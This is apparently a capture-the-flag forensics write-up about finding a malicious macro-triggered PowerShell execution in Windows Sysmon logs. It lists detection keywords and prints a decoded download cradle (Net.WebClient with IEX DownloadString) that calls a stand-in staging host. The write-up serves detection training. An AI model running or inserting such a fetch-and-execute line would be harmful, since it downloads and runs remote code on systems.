# Quartermaster's Tasks

- **Category:** Forensics / Log Analysis (Sysmon)
- **Artifact:** `QM-WS02_events.jsonl` (~1,510 process-creation events)
- **Flag format:** `bunabyte{...}`

## Overview

The challenge gives us a JSONL export of Windows Sysmon Event ID 1 logs from host `QM-WS02.ard.example`. Each line records timestamps, user, image path, command line, parent image, and PIDs:

```json
{
  "TimeCreated": "2026-04-02T07:30:46.696Z",
  "EventID": 1,
  "Channel": "Microsoft-Windows-Sysmon/Operational",
  "Computer": "QM-WS02.ard.example",
  "User": "ARD\\t.sandhu",
  "Image": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
  "CommandLine": "C:\\Windows\\system32\\wbem\\wmiprvse.exe -secured -Embedding",
  "ParentImage": "C:\\Windows\\System32\\svchost.exe",
  "ProcessId": 5663,
  "ParentProcessId": 3444
}
```

The goal was to spot the malicious execution and recover the flag.

## 1. Quick Triage

With ~1,500 lines, reading sequentially wastes time. I filtered for common execution keywords (`powershell`, `-enc`, `EncodedCommand`, `iex`, `downloadstring`, `certutil`, and similar). That narrowed the entire log down to **2 encoded PowerShell commands**.

## 2. Reviewing the Two Hits

### Hit 1 — Inventory Agent (09:15:03 UTC, benign)

```text
User:     ARD\SYSTEM
Parent:   C:\Program Files\Inventory\invagent.exe
Image:    C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Command:  powershell.exe -NoProfile -NonInteractive -EncodedCommand RwBlAHQALQBDAGkAbQ...
```

Decoding the UTF-16LE base64 payload gives:

```powershell
Get-CimInstance Win32_LogicalDisk | Select DeviceID,FreeSpace | Export-Csv C:\Windows\Temp\inv.csv
```

That's just a routine disk inventory export triggered by `invagent.exe` — noisy, not malicious.

### Hit 2 — Word Spawning Hidden PowerShell (11:42:21 UTC, malicious)

Looking at the surrounding events showed a clear sequence:

- `11:42:07` — `ARD\m.okafor` opens `C:\Users\m.okafor\Downloads\Q2_Fuel_Allocation_Annex.docm` in Word.
- `11:42:21` — `WINWORD.EXE` spawns PowerShell with `-nop -w hidden -enc ...`.
- `11:42:23` — a second PowerShell process starts shortly after.

```text
User:     ARD\m.okafor
Parent:   C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE
Image:    C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Command:  powershell.exe -nop -w hidden -enc JABvAHAAPQAn****************...
```

Decoding the UTF-16LE base64 string revealed a download cradle pulling a remote script from `http://fuel-annex-sync.example/s`, with the token stored in `$op`:

```powershell
$op='****************';$u='http://fuel-annex-sync.example/s';$w=New-Object Net.WebClient;IEX $w.DownloadString($u)
```

## Key IOCs

- **Document:** `C:\Users\m.okafor\Downloads\Q2_Fuel_Allocation_Annex.docm`
- **Process chain:** `WINWORD.EXE` -> `powershell.exe -nop -w hidden -enc ...`
- **Staging URL:** `http://fuel-annex-sync.example/s`
- **Host / user / time:** `QM-WS02.ard.example` / `ARD\m.okafor` / `2026-04-02T11:42:21.504Z`

## Flag

```text
bunabyte{****************}
```

## Takeaway

In large Sysmon logs, start by filtering for high-signal patterns — especially suspicious parent-child pairs like Office applications launching script interpreters, and encoded command lines. Here, two grep hits solved the whole challenge.
